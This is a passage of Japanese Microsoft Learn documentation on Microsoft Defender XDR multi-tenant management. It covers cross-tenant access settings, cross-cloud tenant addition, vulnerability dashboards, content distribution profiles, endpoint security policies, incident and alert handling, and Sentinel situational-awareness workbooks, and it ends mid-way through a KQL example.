3. [アプリケーション] タブで、[アクセス] を **[ブロック]** と [ **すべてのアプリケーション**に適用] に設定し、[保存] を選択 **します**。
4. [ **B2B 直接接続**] を選択し、[アクセス状態 **] を [ブロック]** と [ **すべてのユーザー**に適用] に設定します。
5. [アプリケーション] タブで、[アクセス] を **[ブロック]** と [ **すべてのアプリケーション**に適用] に設定し、[保存] を選択 **します**。

ホームテナント(クロスクラウドアクセスを管理するテナント)には他のMFAトラスト設定は必要ありません。

次の手順に従って、ホーム テナントの送信アクセス設定を構成します。

1. [ **テナント間アクセス設定** ] ウィンドウで、[ **送信アクセス**] を選択します。
2. アクセス状態を **[許可]** に設定して、B2B コラボレーションを構成します。
3. [適用対象] で、要件に応じていずれかを選択します。
4. [ **外部アプリケーション] を** 選択し、アクセス状態を **[許可]** に設定します。
5. [適用先] を **[すべての外部アプリケーション**] に設定します。 **保存**を選びます。
6. [ **B2B 直接接続** ] を選択し、アクセス状態を **[ブロック**] に設定します。
7. [適用先] で、[ **すべてのユーザー**] を選択します。
8. [ **外部アプリケーション] を** 選択し、[アクセス状態] を **[ブロック**] に設定します。
9. [適用先] を **[すべての外部アプリケーション**] に設定します。 **保存**を選びます。

##### ターゲットテナント設定の設定

ターゲット テナント組織を追加するには、次の手順を実行します。

1. [Microsoft Entra 管理センター](https://entra.microsoft.com)にサインインします。
2. **ID &gt; 外部 ID &gt; テナント間アクセス設定** の順に移動し、**テナント間アクセス設定** を選択します。
3. **[組織の追加]** を選択します。 追加するorganizationのテナント ID を入力し、[**追加**] を選択します。

ターゲット テナント設定を次のように構成します。

1. 追加した組織に対して **[受信アクセス]** を選択します。
2. [B2B コラボレーション] を [アクセスとユーザーを **許可する]** に設定します。
3. [アプリケーション] タブで、[ **アクセス] を [許可]** と [ **すべてのアプリケーション**に適用] に設定し、[保存] を選択 **します**。
4. [ **B2B 直接接続**] を選択し、[アクセス状態] を **[ブロック]** と [ **すべてのユーザー**に適用] に設定します。
5. [アプリケーション] タブで、[アクセス] を **[ブロック]** と [ **すべてのアプリケーション**に適用] に設定し、[保存] を選択 **します**。
6. [**信頼設定**] を選択し、[**Microsoft Entra テナントからの多要素認証を信頼する**] を選択します。

ターゲットテナントのアウトバウンドアクセス設定は以下の手順に従って設定します:

1. [ **テナント間アクセス設定** ] ウィンドウで、[ **送信アクセス**] を選択します。
2. アクセス状態を **[ブロック**] に設定して、B2B コラボレーションを構成します。
3. [適用先] で、[ **すべてのユーザー**] を選択します。
4. [ **外部アプリケーション] を** 選択し、[アクセス状態] を **[ブロック**] に設定します。
5. [適用先] を **[すべての外部アプリケーション**] に設定します。 **保存**を選びます。
6. [ **B2B 直接接続** ] を選択し、アクセス状態を **[ブロック**] に設定します。
7. [適用先] で、[ **すべてのユーザー**] を選択します。
8. [ **外部アプリケーション] を** 選択し、[アクセス状態] を **[ブロック**] に設定します。
9. [適用先] を **[すべての外部アプリケーション**] に設定します。 **保存**を選びます。

### クラウド環境全体でテナントを管理する

#### 別のクラウドからテナントを追加

他の Microsoft クラウド環境からテナントを管理するには:

1. Microsoft Defenderの [\[マルチテナント管理設定\] ページ](https://mto.security.microsoft.com/settings)に移動します。
2. [ **テナントの追加]** の横にあるドロップダウンを選択し、[ **別のクラウドから追加**] を選択します。

    [Image: [テナントの追加] オプションが強調表示されている [設定] ページのスクリーンショット。]
3. [ **別のクラウドからの追加** ] ウィンドウで、追加するテナントのテナント ID またはドメインを入力し、[テナントの **確認**] を選択します。 検証プロセスでは、追加されたテナントの情報とアクセス許可が確認されます。

    [Image: 検証が強調表示されている [テナントの追加] ペインのスクリーンショット。]
4. 確認が完了したら、[ **テナントの追加]** を選択してプロセスを完了します。

テナントリストには、追加した外部クラウド環境のテナントも含まれます。 Microsoft Defender内の他のテナントと同様に、これらのテナントを管理できるようになりました。

検証プロセス中にエラーが発生した場合は、次のことができます。

- 入力したテナント ID またはドメインを確認します。
- テナントにアクセスするための適切なアクセス許可があることを確認します。

一覧からテナントを削除するには、テナントを選択し、[ **テナントの削除**] を選択します。

他のクラウドからのテナントを追加できた後は、インシデントやデバイスインベントリページなど、他のマルチテナントページでクロスクラウドテナントを確認できます。

Note

クロスクラウド テナントがディストリビューション プロファイルに追加され、その後、クラウド間の可視性から削除されると、テナントの名前はテナントの一覧から削除され、コンテンツ管理に使用できなくなります。 これは、クラウド間の可視性に関する認識された制限事項であり、現在レビュー中です。 詳細については、 [クロスクラウド テナント管理でのコンテンツ割り当ての失敗](https://learn.microsoft.com/ja-jp/defender-xdr/mto-troubleshoot#content-assignment-failure-in-cross-cloud-tenant-management) に関するページを参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-dashboard"} -->
## マルチテナント管理での脆弱性管理 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-dashboard
- Summary: Microsoft Defender XDRのマルチテナント管理における脆弱性管理ダッシュボードの機能について説明します

**適用対象:**

- [Microsoft Defender XDR](https://learn.microsoft.com/ja-jp/defender-xdr/microsoft-365-defender)

### Microsoft Defender 脆弱性の管理 ダッシュボード

マルチテナント管理の Defender 脆弱性の管理 ダッシュボードを使用すると、すべてのテナントにまたがる、次のような集約された概要情報を表示できます。

- すべてのテナントにわたるデバイスの露出スコアと露出レベル。
- 最も露出しているテナントと、各テナントについての脆弱性の数、露出しているデバイスの数、利用可能な推奨事項の数の詳細。

    [Image: Microsoft Defender XDRのマルチテナント管理の Defender 脆弱性管理ダッシュボードのスクリーンショット]

マルチテナント管理のDefender 脆弱性の管理 ダッシュボードには、アクセス権を持つすべてのテナントに対して次の情報が表示されます。

| Area | Description |
| --- | --- |
| **組織の露出スコア** | すべてのテナントにまたがる、脅威や脆弱性に対する組織のデバイスの現状を確認します。 |
| **最も公開されているテナント** | 現在の露出レベルが最も高いテナントをリアルタイムで可視化します。 |
| **露出が最も大きいテナント** | 過去 30 日間で最も露出が増加したテナントを特定します。 |
| **デバイスの露出分布** | すべてのテナントにわたって、公開レベルに基づいて公開されるデバイスの数を確認します。 ドーナツ グラフでセクションを選択すると、各レベルで公開されているデバイスの数が表示されます。 |
| **テナント露出分布** | 公開レベル別に集計された公開テナントの概要を表示します。 |

### テナントの脆弱性の詳細

[**脆弱性管理**] の [**テナント] ページ**には、すべてのテナントの脆弱性情報と、公開されているデバイス、セキュリティに関する推奨事項、脆弱性、重要な CVEs などのテナント固有のレベルが含まれます。

[Image: Microsoft Defender XDRでのマルチテナント脆弱性管理のスクリーンショット]

ページの上部で、テナントの数と次の集計数を表示できます。

- 公開されているデバイス
- 重要な CVE
- 重大度が高い CVE
- セキュリティに関する推奨事項

テナント名を選択して、Microsoft Defender XDR ポータルでそのテナントの[Defender 脆弱性の管理](https://security.microsoft.com/machines) ダッシュボードに移動します。

詳細については、「 [Microsoft Defender 脆弱性管理ダッシュボード](https://learn.microsoft.com/ja-jp/defender-vulnerability-management/tvm-dashboard-insights)」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-distribution-profiles"} -->
## マルチテナント管理での配布プロファイルを使用したコンテンツ配布 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-distribution-profiles
- Summary: Microsoft Defender マルチテナント ポータルでのテナント間のコンテンツ配布について説明します。

Microsoft Defender マルチテナント ポータルでのコンテンツ配布は、ビジネス グループや場所などのカテゴリに基づいて、テナント全体でコンテンツを大規模に整理および管理するのに役立ちます。 配布プロファイルを作成して、カスタム検出ルールなどの既存のコンテンツをソース テナントからターゲット テナントにコピーします。 その後、分散コンテンツは、選択したスコープ内のターゲット テナントで実行されます。

### 配布でサポートされるコンテンツ

配布プロファイルを作成して、次の種類のコンテンツを複数のテナントに配布します。

- [カスタム検出ルール](https://learn.microsoft.com/ja-jp/azure/sentinel/compare-analytics-rules-custom-detections)
- [Microsoft](https://learn.microsoft.com/ja-jp/defender-endpoint/microsoft-defender-endpoint) Defender for Endpoint のお客様にのみサポートされるエンドポイント セキュリティ ポリシー
- Microsoft Sentinel のお客様専用[の分析ルール](https://learn.microsoft.com/ja-jp/azure/sentinel/scheduled-rules-overview)
- Microsoft Sentinel のお客様専用の[自動化ルール](https://learn.microsoft.com/ja-jp/azure/sentinel/create-manage-use-automation-rules)
- [ワークブック](https://learn.microsoft.com/ja-jp/azure/sentinel/monitor-your-data) は Microsoft Sentinel のお客様のみ対象
- パーサー、保存された検索、関数

### 前提条件

次の表に、Microsoft Defender マルチテナント ポータルでコンテンツ配布を使用するための要件を示します。

| 要件 | Description |
| --- | --- |
| **ライセンス要件** | 組織には、Microsoft 365 E5 または Office E5 のサブスクリプションが必要です。 Microsoft Sentinel コンテンツを配布するには、Microsoft Sentinel サブスクリプションが必要です |
| **アクセス許可** | マルチテナント管理で関連するデータを表示および管理するには、個々のテナント レベルで適切なロールとアクセス許可をユーザーに割り当てる必要があります。  コンテンツ配布へのアクセスは、 [Microsoft Defender 統合ロールベースのアクセス制御 (URBAC](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)) のセキュリティ設定 (管理) または Security Data Basic (読み取り) アクセス許可を通じて付与されます。 既定では、これらのロールの両方が **セキュリティ管理者** と **セキュリティ 閲覧者** Microsoft Entra 組み込みロールに割り当てられます。 |
| **代理人アクセス** | [Azure B2B](https://learn.microsoft.com/ja-jp/entra/external-id/add-users-administrator) または [GDAP (CSP パーターのみ)](https://learn.microsoft.com/ja-jp/microsoft-365/lighthouse/m365-lighthouse-setup-gdap) 経由の委任されたアクセスは、少なくとも 1 つの他のテナントに対して取得する必要があります。 |

### 配布プロファイルを作成する

新しい配布プロファイルを作成するには:

1. Microsoft Defender マルチテナント ポータルで、[ [**マルチテナント管理\] &gt; \[コンテンツ配布**](https://mto.security.microsoft.com/contentdistribution) ] ページに移動します。
2. [ **作成] を** 選択して、 **コンテンツ配布プロファイルの作成** ウィザードを開きます。 ウィザードで次の詳細を入力し、必要に応じて **[次へ** ] を選択してタブ内を移動します。 一部のタブは、配布するコンテンツの種類を選択した場合にのみ関連します。

    | タブ | インストラクション |
    | --- | --- |
    | **詳細情報** | コンテンツ配布プロファイルの名前と説明 (省略可能) を入力します。 |
    | **テナントの割り当て** | [ **テナントの追加]** を選択して、配布プロファイルに追加できる使用可能なテナントの一覧を表示し、追加するテナントを選択して、[ **追加**] を選択します。 |
    | **コンテンツ タイプの選択** | コンテンツ タイプはすべて既定で選択されています。 選択内容が、この配布プロファイルで配布するコンテンツと一致することを確認します。 |
    | **コンテンツ タイプ** | 1. [ **コンテンツの追加]** を選択します。 2. 配布プロファイルに追加する関連コンテンツを選択し、[配布プロファイル **に追加]** を選択します。 |

    この時点で、テナントのスコープを定義する必要があります。 配布プロファイルは、プロファイル全体に対して 1 つのスコープをサポートするか、コンテンツ タイプごとに個別のスコープをサポートします。 スコープには、デバイス グループ、ワークスペース、または Microsoft Entra グループを指定できます。

    [ **単一のスコープ]** または **[コンテンツ タイプごとのスコープ]** を選択してこれらのオプションを切り替え、必要に応じて **スコープを編集** して変更を加えます。
3. [ **概要** ] タブで、作成した配布プロファイルの詳細を確認します。 承認されたすべてのテナントを今すぐ同期する場合は、[ **すべての承認されたテナントを同期** する] オプションをオンのままにします。 後で同期する場合は、オフにします。
4. [ **送信] を** 選択して、配布プロファイルの作成を完了します。

**[許可されたすべてのテナントを同期**する] を選択した場合、アクセス許可を持つテナント内のすべてのテナントとスコープが自動的に同期されます。

新しく作成した配布プロファイルは、作成後に [配布プロファイル] ページに表示されます。

[Image: コンテンツ配布プロファイルが作成された [コンテンツ配布] ページのスクリーンショット。]

一覧から配布プロファイルを選択して、コンテンツの追加または削除、テナントの追加、編集、または削除、または配布プロファイルの同期を行います。 ページの上部にあるツール バー オプションを使用して、配布プロファイルを編集、削除、または同期します。

プロファイルを同期する場合は、[最後の同期結果] 列で **同期結果** を確認します。 結果が *部分的に成功* したか *失敗した*場合は、結果を選択して原因を調査します。 結果を選択すると、エラー、推奨事項、影響を受ける資産を含むサイド ウィンドウが表示されます。 例えば次が挙げられます。

[Image: 同期結果のサイド ウィンドウのスクリーンショット。]

Note

発行操作あたりの発行済みアイテムの最大数は 9,500 です。 発行済みアイテムは、テナントの数にテンプレートの数を乗算して計算されます。 たとえば、10 個のターゲット テナントと 95 個のコンテンツ テンプレートを含む 10 の配布プロファイルを発行する場合、発行されたアイテムは 9,500 になります。

### 配布プロファイル間でのコンテンツの同期

アクセス許可を持っているテナントの配布プロファイル間でコンテンツを同期するには:

1. [ **マルチテナント管理 &gt;[Content 配布](https://mto.security.microsoft.com/contentdistribution)** ] ページで、同期する配布プロファイルを選択し、[ **同期**] を選択します。
2. プロンプトで、もう一度 **[同期** ] を選択して、同期操作を確認します。 同期が完了すると、次のいずれかの状態が表示されます。

    - 成功
    - 部分的に成功しました
    - Failure
3. 部分的な成功または失敗が発生した場合は、[ **最後の同期結果** ] 列の値を選択して原因を調査します。

同期結果には、同期されたテナントとコンテンツの数が表示されます。 同期されたテナントは、カスタム検出ルールが正常に適用されたテナントの数を示します。

たとえば、すべてのルールが 3 テナントのうち 3 つのテナントに適用されている場合、カウントは **3 になります**。成功したテナントが 2 つだけの場合、カウントは **2 です**。 同期されたコンテンツは、すべてのターゲット テナント間で同期されたカスタム検出ルールの合計を表します。

### 制限事項

プレイブックをトリガーするオートメーション ルールを配布できない

### トラブルシューティングとエラー処理

同期が失敗する一般的な理由を次に示します。

- ユーザーには、ターゲット テナントに対してカスタム検出ルールを作成するアクセス許可がありません。
- ユーザーには **、コンテンツ ソース**からカスタム検出ルールを読み取るアクセス許可がありません。
- ユーザーにターゲット デバイス スコープに対するアクセス許可がありません。

問題がターゲット テナントにある場合は、さらに診断するために同じカスタム検出ルールを作成してみてください。 ソース データへのアクセスに問題がある場合は、カスタム検出にアクセスしてみてください。

配布プロファイル エラーに関する既知の問題が存在します。 必要なアクセス許可を持たないユーザーが [ポリシー エラーで **割り当てを確認** する] を選択した場合など、一部のシナリオでは、明確なエラー メッセージなしで不確定な読み込み状態が表示されることがあります。 Microsoft Entra が一時的に使用できない場合は、一般的なエラー メッセージや不明なエラー メッセージが表示される場合もあります。 このような場合は、エラー メッセージを閉じて、アクセス許可と Microsoft Entra の可用性を確認します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-endpoint-security-policy"} -->
## マルチテナント管理のエンドポイント セキュリティ ポリシー - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-endpoint-security-policy
- Summary: Microsoft Defender ポータルでDefender XDRマルチテナント管理のエンドポイント セキュリティ ポリシーを管理する方法について説明します。

Microsoft Defender for Endpointセキュリティ ポリシーは、デバイス全体のセキュリティ設定を管理するのに役立ちます。 マルチテナント管理ポータルで、 **エンドポイント &gt; 構成管理 &gt; エンドポイント セキュリティ ポリシー** に移動して、複数のテナント間でこれらの設定を管理します。

詳細については、「[Microsoft Defender for Endpointでのエンドポイント セキュリティ ポリシーの管理](https://learn.microsoft.com/ja-jp/defender-endpoint/endpoint-security-policies-configure)」を参照してください。

### Prerequisites

マルチテナント管理でエンドポイントセキュリティポリシーを使用する前に、以下の前提条件が満たされていることを確認してください。

- マルチテナント管理でエンドポイント セキュリティ ポリシーを使用するには、Microsoft Defender for Endpointが必要です。
- マルチテナント管理のエンドポイント セキュリティ ポリシー ページにアクセスするには、セキュリティ管理者が各テナントにアクセス許可を持っている必要があります。
- [**エンドポイント セキュリティ ポリシー]** ページは、[Microsoft Defender XDRのセキュリティ管理者ロールを持つユーザー](https://learn.microsoft.com/ja-jp/defender-endpoint/assign-portal-access)のみが使用できます。 セキュリティ 閲覧者などの他のユーザー ロールは、[ **エンドポイント セキュリティ ポリシー** ] ページへのアクセスを提供しません。

    ユーザーがMicrosoft Defender ポータルでポリシーを表示するアクセス許可を持っている場合、表示されるデータは Intune のアクセス許可によって異なります。 Intune のロールベースのアクセス制御 (適用されている場合) は、一覧に表示されるポリシーを制御します。

    [Intune の組み込みロール "Endpoint Security Manager" をセキュリティ](https://learn.microsoft.com/ja-jp/intune/intune-service/fundamentals/role-based-access-control#built-in-roles)管理者に割り当てることをお勧めします。 このロールは、Intune とMicrosoft Defender XDRの間でアクセス許可を調整するのに役立ちます。

### 新しいセキュリティ ポリシーを作成するか、既存のセキュリティ ポリシーを編集する

マルチテナント ポータルでは、シングル テナント ポータルと同じ方法でエンドポイント セキュリティ ポリシーを作成します。 手順については、「 [エンドポイント セキュリティ ポリシーの作成」を](https://learn.microsoft.com/ja-jp/defender-endpoint/endpoint-security-policies-configure#create-an-endpoint-security-policy)参照してください。

違いは次のとおりです。

- 開始する前に、ポリシーを作成するテナントを選択します。 各ポリシーは特定のテナントに対して作成され、一度に作成できるテナントは 1 つだけです。

    例えば次が挙げられます。

    [Image: マルチテナント管理のエンドポイント セキュリティ ポリシー ページのポリシー作成ページのスクリーンショット。]
- スコープ タグを編集するには、[Microsoft Intune管理センター](https://intune.microsoft.com/)に移動します。 Intune 管理センターはまだマルチテナント管理をサポートしていないため、シングル テナント ポータルでスコープ タグを編集する必要があります。

[ **検索** ] オプションと **[フィルター]** オプションを使用して、[ **エンドポイント セキュリティ ポリシー** ] ページで特定のポリシーを見つけます。 テナント名、ポリシー カテゴリ、ポリシーの種類、ターゲットでポリシーをフィルター処理できます。

[エンドポイント セキュリティ ポリシー] ページでポリシーを選択し、[編集] または [削除] を選択して、セキュリティ ポリシーを **編集** または **削除します**。 例えば次が挙げられます。

[Image: Microsoft Defender XDRのマルチテナント管理の [エンドポイント セキュリティ ポリシー] ページの編集ウィンドウのスクリーンショット。]

### エンドポイント セキュリティ ポリシーの状態を確認する

ポリシーが作成されたことを確認するには、一覧からポリシーを選択し、ポリシー名をクリックします。 ポリシー ページが新しいタブで開きます。**編集 &gt; ポリシー ページを開く**から開くこともできます。

ポリシー ページには、ポリシーの状態、適用先のデバイス、割り当てられたグループが表示されます。

[Image: Microsoft Defender XDRのマルチテナント管理のポリシー ページのスクリーンショット。]

Microsoft Intune管理センターでポリシーを表示することもできます。 Intuneでポリシーを見るには、ポリシーページで「More actions (...)」を選択し、その後「 **Intuneで見る」**を選択してください。

### 分散ポリシーを表示する

テナント間で分散されたポリシーは、ツリー ビューに表示されます。 元のポリシーが親であり、その下にコピーが一覧表示されます。 例えば次が挙げられます。

[Image: 分散ポリシーを強調表示しているマルチテナント管理の [エンドポイント セキュリティ ポリシー] ページのスクリーンショット]

[ **最後の配布状態]** 列には、分散コピーの全体的な状態が表示されます。 **[テナント**] および **[配布プロファイル]** 列には、ポリシーを受け取ったテナントが表示されます。 詳細については、「 [マルチテナント管理でのコンテンツの配布](https://learn.microsoft.com/ja-jp/defender-xdr/mto-distribution-profiles)」を参照してください。

ヒント

さらに詳しく知りたいですか？ Tech Community 内の Microsoft Security コミュニティにご参加ください: 「[Microsoft Defender XDR Tech Community](https://techcommunity.microsoft.com/t5/microsoft-365-defender/bd-p/MicrosoftThreatProtection)」。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-incidents-alerts"} -->
## Microsoft Defenderマルチテナント管理でインシデントとアラートを表示および管理する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-incidents-alerts
- Summary: Microsoft Defender のマルチテナント管理において、複数のテナントと Microsoft Sentinel ワークスペースにまたがるインシデントとアラートを表示、トリアージ、管理します。

Defenderポータルのマルチテナント管理は、複数のテナントとMicrosoft Sentinelワークスペースのデータを一か所にまとめます。 セキュリティオペレーションセンター(SOC)のアナリストは、Microsoft Defender XDRおよびMicrosoft Sentinel全体で脅威を迅速に発見し対応できます。 DefenderプラットフォームにMicrosoft Sentinelワークスペースを搭載しているテナントであれば、SIEMやXDRデータにまたがるインシデントやアラートをトリアージできます。

注:

この記事のインシデント管理ガイダンスは、Microsoft Defenderのマルチテナント管理におけるレガシーインシデント体験について説明しています。 インシデントケースはプレビュー段階であり、インシデント管理に推奨される経験です。 レガシーインシデント体験はプレビュー中も引き続き利用可能です。 テナント間でのインシデントケースおよび一般的なケースの閲覧および管理については、[Microsoft Defenderマルチテナントポータルの「複数テナント間でのケースの表示および管理](https://learn.microsoft.com/ja-jp/defender-xdr/mto-manage-cases)」をご覧ください。

この記事では、 **Incidents & alerts** ページを使って複数のテナントやワークスペースからのインシデントやアラートの閲覧、調査、管理方法を紹介します。

### インシデントの閲覧と調査(レガシー)

インシデントを表示または調査するには:

1. Microsoft Defender マルチテナント管理で、[\[インシデント\] ページ](https://mto.security.microsoft.com/incidents) に移動します。 [ **テナント名** ] 列と **[ワークスペース] 列には、** インシデントが発生元のテナントが表示されます。

    [Image: Microsoft Defender のマルチテナント インシデント ページのスクリーンショット。]
2. 表示するインシデントを選択します。 ポップアップが開き、インシデントの詳細ウィンドウが開きます。ここで、次のことができます。

    - **Microsoft Defenderポータル**の新しいタブでインシデントを開くには、「[インシデントページを開く](https://security.microsoft.com)」を選択してください。
    - インシデントの割り当て、タグ付け、分類、またはステータス変更を行うために **「インシデント管理** 」を選択します。

詳細は「[Microsoft Defender ポータル(レガシー)のインシデント調査](https://learn.microsoft.com/ja-jp/defender-xdr/investigate-incidents)」をご覧ください。

### 複数のインシデントを管理する(レガシー)

注:

現時点では、同じテナントから複数のインシデントのみを割り当てることができます。

複数のテナントとワークスペース間でインシデントを管理するには:

1. Microsoft Defender マルチテナント管理で、[\[インシデント\] ページ](https://mto.security.microsoft.com/incidents) に移動します。
2. インシデントの一覧から管理するインシデントを選択し、[ **インシデントの管理**] を選択します。

    [Image: Microsoft Defender のマルチテナント管理にある [インシデント] ページで、[インシデントの管理] オプションが強調表示されたスクリーンショット。]

フライアウトパネルでは、複数のテナント間でインシデントのステータスを同時に割り当て、タグ付け、分類、または変更できます。

Microsoft Defender ポータルでのインシデントの詳細については、「[インシデントの管理](https://learn.microsoft.com/ja-jp/defender-endpoint/manage-incidents)」を参照してください。

### アラートの表示と調査

アラートを表示または調査するには:

1. マルチテナント管理の [\[アラート\] ページ](https://mto.security.microsoft.com/alerts) に移動し、表示するアラートを選択します。 ポップアップ パネルが開き、アラートの詳細ページが表示されます。

    [Image: Microsoft Defender のマルチテナント管理におけるアラートの詳細ページのスクリーンショット。]
2. アラートの詳細ウィンドウから、次のことができます。

    - **アラート ページを開く**、**アラートを別のインシデントに移動する**、または **アラートを調整する** を選択すると、そのテナントの [Microsoft Defender ポータル](https://security.microsoft.com) でアラートが新しいタブに開きます。
    - アラートの割り当て、分類、または状態を変更するために **「アラート管理** 」を選択してください。

詳細については、[アラートの調査](https://learn.microsoft.com/ja-jp/defender-endpoint/investigate-alerts)を参照してください。

### 複数のアラートを管理する

複数のテナントとワークスペース間でアラートを管理するには:

1. Microsoft Defender マルチテナント管理の[\[アラート\] ページ](https://mto.security.microsoft.com/alerts)に移動します。
2. アラートの一覧から管理するアラートを選択し、[ **アラートの管理**] を選択します。

    [Image: Microsoft Defender のマルチテナント管理で、選択したアラートの [アラートの管理] オプションが強調表示されているスクリーンショット。]

アラート **管理** ペインを使って、複数のアラートのステータス設定、割り当て、分類、コメントの追加を同時に行ってください。 テナント間でステータス、分類、コメントを設定できます。 ただし、アラートは同じテナントからしか割り当てられません。

詳細については、「アラートの [管理](https://learn.microsoft.com/ja-jp/defender-xdr/investigate-alerts#manage-alerts)」を参照してください。

### 移動アラート(レガシー)

関連するセキュリティ イベントをより適切に整理して関連付けるために、アラートを別のインシデントに移動します。 たとえば、複数のアラートが同じセキュリティ侵害の一部であり、それらすべてを同じインシデントに含める必要がある場合があります。 関連するアラートを同じインシデントにグループ化すると、すべての関連情報がグループ化され、より効率的な調査と対応が可能になります。

1 つ以上のアラートを移動するには:

- [アラート] ページ**で**、1 つ以上のアラートを選択し、[**アラートの移動**] を選択します
- アラートの詳細ウィンドウまたはアラートの詳細ページで、[**アラートを別のインシデントに移動する**] を選択します

[ **アラートを別のインシデントに移動** する] ウィンドウで、新しいインシデントを作成するか、既存のインシデントを使用するかを定義します。 既存のインシデントを使用する場合は、名前または ID でインシデントを検索し、変更の理由を追加します。 いずれの場合も、[保存] を選択する前に、変更を説明するコメントを追加 **します**。

詳細なガイダンスについては、[Microsoft Defenderポータル(レガシー)の「インシデントから別のインシデントへアラートを移動](https://learn.microsoft.com/ja-jp/defender-xdr/move-alert-to-another-incident)する」をご覧ください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-investigate-across-tenants"} -->
## テナント間の状況認識 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-investigate-across-tenants
- Summary: Microsoft Defender および Microsoft Sentinel ワークブックを使って、テナント間で状況認識を構築し、脅威活動、共有インジケーター、インシデントを比較します。

テナント間の状況認識により、セキュリティアナリストは管理する組織全体の脅威活動やインシデント動向を把握できます。 ある組織で見つかった疑わしいドメインやIPアドレスは、他の組織にも現れることがあります。 テナント間の活動を比較することで、共有される脅威を特定し、どこから最初に調査すべきかを判断できます。

Microsoft Defender マルチテナント管理の組み込みの状況認識ワークブックを使用して、テナントの状態、トレンド、および指標を確認できます。 管理されたワークスペースのアラートやインシデントと、家庭用ワークスペースの脅威インテリジェンスを組み合わせたカスタム Microsoft Sentinel ワークブッククエリで分析を拡張できます。

この記事では、テナントの範囲を選択し、20 のカスタムクエリ例を用いて状況認識ダッシュボードを構成する方法を示します。 これらの例は、組み込みワークブック内の保証されたビューについて説明するものではありません。 始める前に、テナントアクセス、ワークスペース権限、およびホームワークスペース脅威インテリジェンスに関する前提条件を確認してください。

### Prerequisites

- Microsoft Defender ポータルでの Microsoft Sentinel へのアクセス。
- Microsoft Entra B2Bを通じて複数のテナントへのアクセス。 Granular delegated admin privileges(GDAP)は Microsoft Sentinel データをサポートしません。 セットアップ要件については、「[Microsoft Defender マルチテナント管理の設定](https://learn.microsoft.com/ja-jp/defender-xdr/mto-requirements)」を参照してください。
- 調査対象のワークスペースに対して、少なくとも **Microsoft Sentinel Reader** アクセス権が必要です。 カスタムブック作成には、ホームワークスペースを含むリソースグループに **ワークブックコントリビューター** が必要です。 [Microsoft Sentinel における役割と権限](https://learn.microsoft.com/ja-jp/azure/sentinel/roles)を参照してください。
- 組み込みの状況認識ワークブックを使用するための、自宅テナントのプライマリ ワークスペース内の脅威インテリジェンス データ。
- カスタムのクロスワークスペースワークブッククエリの場合、管理テナント内のホームワークスペースと、Azure Lighthouse によってターゲットの Microsoft Sentinel ワークスペースへのアクセスが委任されていることが必要です。 「[大規模で Microsoft Sentinel ワークスペースを管理する](https://learn.microsoft.com/ja-jp/azure/lighthouse/how-to/manage-sentinel-workspaces)」を参照してください。
- カスタムの脅威インテリジェンス相関のために、ホーム ワークスペースの `ThreatIntelIndicators` テーブル内の厳選されたインジケーター。 脅威アクターの相関関係でも `ThreatIntelObjects` テーブルを使用します。

### 調査するテナントを選択します

組み込みの状況認識ワークブックから始めて、対象テナントの健康状態、トレンド、指標を確認できます。

1. [Microsoft Defender マルチテナント管理](https://mto.security.microsoft.com)にサインインします。
2. **Microsoft Sentinel**&gt;**ワークブックを選択し**、**Situational Awareness** カードのボタンを選択します。
3. 右上のテナントセレクターを使用して、含めるテナントを選択します。 特定のワークスペースを選択するには、[ **選択範囲の編集**]を選択します。
4. ホーム テナントを含め、そのプライマリ ワークスペースに脅威インテリジェンス データが含まれていることを確認し、**「適用」** を選択します。
5. グローバルフィルターやサブタブを使用して、選択したスコープのヘルス状態および脅威インサイトを確認します。 さらなる調査が必要なテナントや期間を特定してください。

内蔵ワークブックはホームテナントからの脅威インテリジェンスのみを使用します。 この設定は変えられません。 また、マルチテナントの **ワークブック** ページからはワークブックを作成または編集することもできません。 詳細については、「[マルチテナント管理でワークブックを使用する](https://learn.microsoft.com/ja-jp/defender-xdr/mto-workbooks)」を参照してください。

### カスタムの状況認識ダッシュボードを作成する

カスタムワークブックを、脅威インテリジェンスのヘルスとマッチング、テナント間インジケーター相関、インシデント運用の3つのグループに整理します。 これらのグループを使って、テナントの活動の概要から、注意が必要な指標やインシデントへと移行します。

1. 管理テナントのホームワークスペースでワークブックを作成します。 ワークブック作成手順については、「[Microsoft Sentinel で収集したデータをワークブックで可視化](https://learn.microsoft.com/ja-jp/azure/sentinel/monitor-your-data)する」を参照してください。
2. 各ターゲットワークスペースとホームワークスペースごとにワークスペースマッピングを定義します。 Kusto クエリ言語(KQL) `workspace()` 関数を使用して、 `SecurityAlert` テーブルと `SecurityIncident` テーブルを参照します。
3. ワークスペース クエリを明示的な `union` を使用して組み合わせます。 各ワークスペースブランチにソーステナントの `TenantId` と `TenantName` タグを付け、結果がテナントのコンテキストを保持できるようにします。
4. 調査時間範囲、タイムグレイン、上限N限度、警報の重大度、および脅威タイプのパラメータを追加します。 時系列ビューには、1時間または2時間などの明示的な正の時間グレインを使用してください。
5. 脅威インテリジェンスビューでは、ホームワークスペースの `ThreatIntelIndicators` から有効かつ期限切れのないインジケーターを読み込み、その観察可能な値とアラートから抽出されたエンティティを照合します。
6. ワークブックを脅威インテリジェンスビュー、テナント間インジケーター相関、インシデント運用ビューに整理します。 影響を受ける組織を特定できるように、テナント情報を結果に保持してください。

クエリ構文およびクロスワークスペース制約については、「[Log Analytics ワークスペース間でデータをクエリ](https://learn.microsoft.com/ja-jp/azure/azure-monitor/logs/cross-workspace-query)する」を参照してください。

#### 例クエリを準備する

例では、1つのターゲットワークスペースと1つのホームワークスペースを使用しています。 追加する各ワークスペースごとにマッピングとユニオンブランチを追加します。 以下のマッピングはアラートテーブルとインシデントテーブルに短い名前を与えています:

```kql
// Workspace mappings: one per tenant you protect, plus the home tenant
let SecurityAlert1 =
